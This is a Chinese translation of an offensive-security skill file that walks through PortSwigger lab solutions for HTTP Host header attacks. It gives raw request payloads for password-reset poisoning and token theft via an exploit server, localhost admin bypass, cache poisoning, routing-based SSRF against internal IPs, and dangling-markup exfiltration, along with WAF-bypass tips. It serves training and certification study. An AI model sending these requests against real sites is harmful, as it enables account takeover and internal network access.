---
name: HTTP Host Header Attacks — Deep Dive
title: HTTP Host 头攻击 — 深度剖析
description: 完整的 PortSwigger 深度剖析，针对每一种实验环境变体给出精确 Payload，包含零日技术。
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [portswigger, deep-dive, exploitation, zero-day, lab-solutions]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/host-header/SKILL.md
license: Apache-2.0（仓库 LICENSE）
author: 未署名（上游仓库）
---

# HTTP Host 头攻击 — 深度剖析

> **深度剖析实验手册** — 覆盖每一种 PortSwigger 实验环境变体，给出精确 Payload、
> 绕过技术与零日扩展。🟢 学徒 🟡 从业者 🔴 专家

## 使用场景
- BSCP 认证备考
- 真实漏洞赏金狩猎
- 构建漏洞利用链
- 理解绕过技术

## 前置条件
- Burp Suite Professional
- Burp Collaborator / interactsh
- 已配置代理的浏览器


## 工作流程
### 阶段 1：侦察
- 识别输入向量、参数与应用行为。
### 阶段 2：利用
- 应用标准实验环境 Payload。
### 阶段 3：零日升级
- 对过滤器进行模糊测试、绕过 WAF，并与其他漏洞组合。

## 实验手册

### 实验 1：基础密码重置投毒 🟢 学徒
```http
POST /forgot-password HTTP/1.1
Host: EXPLOIT-SERVER

username=carlos
```
发送给 carlos 的重置链接包含你的 Host → 从访问日志中窃取令牌。
---

### 实验 2：认证绕过 🟡 从业者
```http
GET /admin HTTP/1.1
Host: localhost
```
---

### 实验 3：歧义请求缓存投毒 🟡 从业者
```http
GET / HTTP/1.1
Host: TARGET
Host: EXPLOIT-SERVER
```
重复的 Host 头 — 后端使用第二个，缓存以第一个为键。
---

### 实验 4：基于路由的 SSRF 🟡 从业者
```http
GET /admin HTTP/1.1
Host: 192.168.0.§1§
```
Host 头控制到内部后端的路由。扫描管理面板。
---

### 实验 5：解析缺陷导致的 SSRF 🟡 从业者
```http
GET https://TARGET/admin HTTP/1.1
Host: 192.168.0.1
```
请求行中的绝对 URL → 某些服务器反而使用 Host 头进行路由。
---

### 实验 6：连接状态攻击 🔴 专家
第一个请求：合法 Host。Keep-alive → 第二个请求：`Host: 192.168.0.1`。服务器复用了已通过校验的连接状态。
---

### 实验 7：悬空标记密码重置 🔴 专家
```http
Host: TARGET:arbitraryport/exploit-server.com/?
```
密码重置邮件中包含被截断的 URL，通过悬空标记将令牌泄露到你的服务器。
---


## 蓝队检测
- 监控访问日志中的异常 Payload。
- 在适用处实施严格的输入验证与参数化查询。
- 创建用于屏蔽通用攻击模式的 WAF 规则。

## 零日研究
当标准技术失败时：
1. 识别过滤器/WAF
2. 使用 Burp Intruder 自定义字典进行模糊测试
3. 在 GitHub/Twitter 上搜索新的绕过方法
4. 与其他漏洞组合以升级影响
5. 尝试编码变体：URL、双重 URL、Unicode、十六进制


## 关键概念
| 概念 | 描述 |
|---------|-------------|
| PortSwigger 向量 | 针对各类漏洞的标准化方法。 |
| Payload 编码 | 修改 Payload 以绕过基于简单字符串匹配的 WAF。 |


## 输出格式
```
漏洞深度剖析报告
==============================
目标向量：[端点]
绕过技术：[绕过方式说明]
使用的 Payload：[Payload]
影响说明：[影响]
```

## 🔵 蓝队
- 部署健壮的 WAF 规则以检测异常。
- 监控日志中的异常访问模式。

## 🛡️ 修复与缓解策略
- **输入验证：** 净化并严格对所有输入进行类型检查。
- **最小权限：** 限制组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- [PortSwigger Labs](https://portswigger.net/web-security/all-labs)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)
- [HackTricks](https://book.hacktricks.xyz/)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/host-header/SKILL.md)
> 作者：未署名（上游仓库）；许可证：Apache-2.0（仓库 LICENSE）
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
